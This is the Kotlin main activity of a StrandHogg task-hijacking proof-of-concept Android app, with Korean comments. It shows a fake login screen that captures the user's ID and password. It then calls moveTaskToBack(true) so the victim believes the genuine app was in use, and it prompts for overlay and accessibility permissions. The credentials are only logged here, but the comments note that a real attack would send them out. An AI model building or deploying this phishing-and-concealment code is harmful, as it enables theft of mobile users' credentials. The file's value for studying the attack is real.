package com.taskhijack.poc

import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.util.Log
import android.view.View
import android.widget.Toast
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import com.taskhijack.poc.databinding.ActivityMainBinding

/**
 * Task Hijacking(StrandHogg) PoC 의 유일한 화면.
 *
 * 실제 피싱 앱처럼 "로그인 화면"만 노출한다. 사용자가 자격 증명을 입력하고
 * 로그인 버튼을 누르면, 리얼리티를 위해 입력값을 가로챈 뒤(로그로만 확인)
 * moveTaskToBack(true) 를 호출하여 악성 태스크를 즉시 백그라운드로 보낸다.
 *
 * 이렇게 하면 화면 전환이 자연스럽게 보여, 사용자는 자신이 조작했던 것이
 * 정상 앱이었다고 착각하게 된다. (StrandHogg 공격의 은닉 단계)
 */
class MainActivity : AppCompatActivity() {

    private lateinit var binding: ActivityMainBinding
    private var waitingForOverlayPermission = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // ViewBinding 으로 레이아웃을 연결한다.
        binding = ActivityMainBinding.inflate(layoutInflater)
        setContentView(binding.root)

        binding.btnLogin.setOnClickListener {
            handleFakeLogin()
        }

        if (OverlayAccessibilityService.OVERLAY_ENABLED) {
            binding.btnOverlayPermission.setOnClickListener {
                openOverlayPermissionSettings()
            }

            binding.btnAccessibilitySettings.setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }

            if (!Settings.canDrawOverlays(this)) {
                showOverlayPermissionDialog()
            }
        } else {
            binding.btnOverlayPermission.visibility = View.GONE
            binding.btnAccessibilitySettings.visibility = View.GONE
        }
    }

    override fun onResume() {
        super.onResume()
        if (waitingForOverlayPermission) {
            waitingForOverlayPermission = false
            val message = if (Settings.canDrawOverlays(this)) {
                R.string.overlay_permission_granted
            } else {
                R.string.overlay_permission_not_granted
            }
            Toast.makeText(this, message, Toast.LENGTH_LONG).show()
        }
    }

    private fun showOverlayPermissionDialog() {
        AlertDialog.Builder(this)
            .setTitle(R.string.overlay_permission_dialog_title)
            .setMessage(R.string.overlay_permission_dialog_message)
            .setPositiveButton(R.string.open_settings) { _, _ ->
                openOverlayPermissionSettings()
            }
            .setNegativeButton(android.R.string.cancel, null)
            .show()
    }

    private fun openOverlayPermissionSettings() {
        waitingForOverlayPermission = true
        val intent = Intent(
            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
            Uri.parse("package:$packageName")
        )
        startActivity(intent)
    }

    /**
     * 가짜 로그인 처리.
     * 실제 공격에서는 이 지점에서 탈취한 자격 증명을 외부로 전송하지만,
     * PoC 에서는 위험 행위 없이 로그로만 남기고 태스크를 백그라운드로 보낸다.
     */
    private fun handleFakeLogin() {
        val id = binding.etId.text?.toString().orEmpty()
        val pw = binding.etPassword.text?.toString().orEmpty()

        // 데모 목적의 로그. 실제 데이터 유출 코드는 포함하지 않는다.
        Log.d(TAG, "captured credentials -> id=$id, pw.length=${pw.length}")

        Toast.makeText(
            this,
            getString(R.string.login_processing),
            Toast.LENGTH_SHORT
        ).show()

        // 요청 사항: moveTaskToBack 을 true 로 지정.
        // true 는 이 액티비티가 태스크의 루트가 아니더라도 태스크를
        // 강제로 백그라운드로 이동시킨다. 이를 통해 정상 앱 화면이 드러나며
        // 공격이 사용자에게 들키지 않게 된다.
        if (TASK_HIJACKING_ENABLED) {
            moveTaskToBack(true)
        }
    }

    companion object {
        const val TASK_HIJACKING_ENABLED = true
        private const val TAG = "TaskHijackPoC"
    }
}
